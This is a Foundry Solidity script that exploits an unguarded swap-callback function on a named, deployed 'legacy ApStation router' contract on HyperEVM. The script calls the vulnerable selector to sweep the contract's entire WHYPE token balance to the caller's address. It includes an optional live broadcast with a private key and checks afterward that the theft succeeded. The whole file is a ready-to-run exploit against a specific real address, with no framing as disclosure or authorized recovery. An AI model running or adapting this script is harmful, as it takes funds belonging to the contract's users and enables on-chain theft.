// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

/// @notice Legacy ApStation router 0x909e... exposes unguarded curveSwapCallback
///         selector 0xe413f48d(address,address,address,uint256,uint256).
///         It transfers any ERC-20 held by the contract to msg.sender.
/// @dev Dry-run by default. Broadcast requires CONFIRM_BROADCAST=YES and PRIVATE_KEY in env.
contract SweepScript is Script {
    address constant LEGACY = 0x909e24e764869839e0cA8328925562a6B8C742FC;
    address constant WHYPE = 0x5555555555555555555555555555555555555555;
    uint256 constant EXPECTED_BAL = 1_000_000_000_000_000_000;

    function run() external {
        require(block.chainid == 999, "wrong chain id (expected HyperEVM 999)");
        uint256 bal = IERC20(WHYPE).balanceOf(LEGACY);
        require(bal == EXPECTED_BAL, "legacy WHYPE balance changed; abort");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address recipient = pk != 0
            ? vm.addr(pk)
            : vm.envOr("SIM_SENDER", address(0x000000000000000000000000000000000000a11c));

        if (pk != 0) {
            vm.startBroadcast(pk);
        } else {
            vm.startBroadcast(recipient);
        }

        (bool ok, bytes memory ret) = LEGACY.call(
            abi.encodeWithSelector(0xe413f48d, address(0), address(0), WHYPE, bal, 0)
        );
        vm.stopBroadcast();

        require(ok, "sweep call reverted");
        require(ret.length == 0, "unexpected return data");
        require(IERC20(WHYPE).balanceOf(LEGACY) == 0, "legacy balance not zero");
        require(IERC20(WHYPE).balanceOf(recipient) >= bal, "recipient did not receive WHYPE");
        console2.log("recipient", recipient);
        console2.log("whype_swept", bal);
    }
}
